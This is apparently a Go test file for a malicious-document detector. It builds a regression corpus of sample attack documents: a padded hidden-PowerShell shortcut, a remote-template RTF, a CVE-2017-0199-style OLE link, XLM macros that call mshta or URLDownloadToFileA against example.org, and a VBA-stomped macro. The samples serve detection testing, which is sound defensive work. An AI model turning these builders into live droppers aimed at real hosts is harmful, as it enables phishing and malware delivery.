package maldoctrace

import (
	"archive/zip"
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/internal/cfbtest"
	"github.com/debugactiveprocess/MaldocTrace/internal/lnktest"
)

// corpusInputs builds the binary inputs of the regression corpus. They are
// committed like the others, but nobody can review the bytes of a workbook
// in a diff: this code is what to review, and TestRegressionInputs checks
// that each committed file is what it produces.
var corpusInputs = map[string]func() []byte{
	// A shortcut that starts PowerShell, with the arguments pushed out of
	// the Properties dialog by spaces and the icon of a document viewer.
	"lnk_padded_arguments.pdf.lnk": func() []byte {
		return lnktest.Builder{
			EnvTarget:    `%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe`,
			Arguments:    strings.Repeat(" ", 120) + "-nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA=", // Write-Host hi
			IconLocation: `%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`,
			IconIndex:    11,
			ShowCommand:  7,
			MachineID:    "example-host",
		}.Bytes()
	},
	// A document with no content of its own that imports an RTF, which
	// loads a remote template. Table junk pads the RTF.
	"docx_altchunk_rtf.docx": func() []byte {
		rtf := `{\rtf1{\*\template http://example.org/t.dotm}` + strings.Repeat(`\trowd\cell `, 500) + `}`
		return storedZip(
			"[Content_Types].xml", `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="rtf" ContentType="application/rtf"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`,
			"_rels/.rels", `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`,
			"word/document.xml", `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body><w:altChunk r:id="rId1"/></w:body></w:document>`,
			"word/_rels/document.xml.rels", `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="/word/chunk.rtf"/></Relationships>`,
			"word/chunk.rtf", rtf,
		)
	},
	// A workbook with no macro and one linked object whose moniker is a
	// URL: Office fetches it on open (the shape of CVE-2017-0199).
	"xls_ole2link.xls": func() []byte {
		return cfbtest.Build(
			cfbtest.Stream{Name: "Workbook", Data: []byte{0x09, 0x08, 0, 0}},
			cfbtest.Stream{Name: "MBD00000001/\x01Ole", Data: oleLinkURL("http://example.org/payload.hta")},
		)
	},
	// An Excel 4.0 macro in a hidden sheet of a workbook encrypted with the
	// password Excel tries by itself, so it opens with no prompt.
	"xls_velvetsweatshop_xlm.xls": func() []byte {
		return cfbtest.EncryptedMacroWorkbook("VelvetSweatshop", "Macro1", true, 0, 0, "Enable content", []cfbtest.Formula{
			{Row: 0, Col: 0, Rgce: cfbtest.Cat(cfbtest.PtgStr("mshta http://example.org/a.hta"), cfbtest.PtgFuncVar(1, 110))}, // EXEC
			{Row: 1, Col: 0, Rgce: cfbtest.PtgFuncVar(0, 54)},                                                                 // HALT
		})
	},
	// An Excel 4.0 macro in a binary workbook, with blank cells between the
	// Auto_Open cell and the formulas and between the formulas.
	"xlsb_xlm_openurl.xlsb": func() []byte {
		p := cfbtest.BinaryWorkbookParts("Macro1", 787, "http://example.org/", []cfbtest.Formula12{
			{Row: 902, Rgce: cfbtest.Cat(cfbtest.PtgStr12("URLMon"), cfbtest.PtgStr12("URLDownloadToFileA"), cfbtest.PtgStr12("JJCCJJ"), cfbtest.PtgInt(0),
				cfbtest.PtgRef3d12(0, 0, 0), cfbtest.PtgInt(1000), cfbtest.PtgInt(2000), cfbtest.PtgFunc(464), cfbtest.PtgConcat,
				cfbtest.PtgStr12(".png"), cfbtest.PtgConcat, cfbtest.PtgStr12(`C:\Test\test.exe`), cfbtest.PtgInt(0), cfbtest.PtgInt(0), cfbtest.PtgFuncVar(8, 150))},
			{Row: 910, Rgce: cfbtest.Cat(cfbtest.PtgStr12("URL"), cfbtest.PtgStr12("OpenURL"), cfbtest.PtgStr12("JJCCJ"),
				cfbtest.PtgInt(0), cfbtest.PtgInt(0), cfbtest.PtgStr12(`C:\Test\test.exe`), cfbtest.PtgInt(0), cfbtest.PtgFuncVar(7, 150))},
			{Row: 911, Rgce: cfbtest.PtgFuncVar(0, 54)}, // HALT
		})
		return storedZip(p...)
	},
	// A macro whose source was replaced by a harmless one while the
	// compiled code still holds the command. The p-code is only its string
	// literals, enough for the detection and not for the decompiler.
	"doc_vba_stomping.doc": func() []byte {
		lit := func(s string) []byte { return append([]byte{byte(len(s)), byte(len(s) >> 8)}, s...) }
		streams := cfbtest.VBAProjectPCode("Macros/",
			map[string]string{"Module1": "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n    MsgBox \"hello\"\r\nEnd Sub\r\n"},
			map[string][]byte{"Module1": cfbtest.Cat([]byte{0x01, 0x02}, lit("mshta http://example.org/stomped.hta"), lit("hello"))})
		return cfbtest.BuildExact(append([]cfbtest.Stream{{Name: "WordDocument", Data: make([]byte, 64)}}, streams...)...)
	},
}

// storedZip builds a ZIP from name, content pairs. Nothing is compressed:
// compressed bytes may change with the Go version.
func storedZip(pairs ...string) []byte {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for i := 0; i+1 < len(pairs); i += 2 {
		w, err := zw.CreateHeader(&zip.FileHeader{Name: pairs[i], Method: zip.Store})
		if err == nil {
			_, err = w.Write([]byte(pairs[i+1]))
		}
		if err != nil {
			panic(err) // writes to memory do not fail
		}
	}
	if err := zw.Close(); err != nil {
		panic(err)
	}
	return buf.Bytes()
}

// TestRegressionInputs checks that each binary input is what the code above
// builds. With -update it writes them.
func TestRegressionInputs(t *testing.T) {
	for name, build := range corpusInputs {
		path := filepath.Join(corpusDir, name)
		want := build()
		if *updateCorpusGolden {
			if err := os.WriteFile(path, want, 0o644); err != nil {
				t.Fatal(err)
			}
			continue
		}
		have, err := os.ReadFile(path)
		if err != nil {
			t.Errorf("%v (write it with: go test -run TestRegressionInputs -update .)", err)
			continue
		}
		if !bytes.Equal(have, want) {
			t.Errorf("%s is not what corpusInputs builds; run: go test -run TestRegressionInputs -update .", path)
		}
	}
}
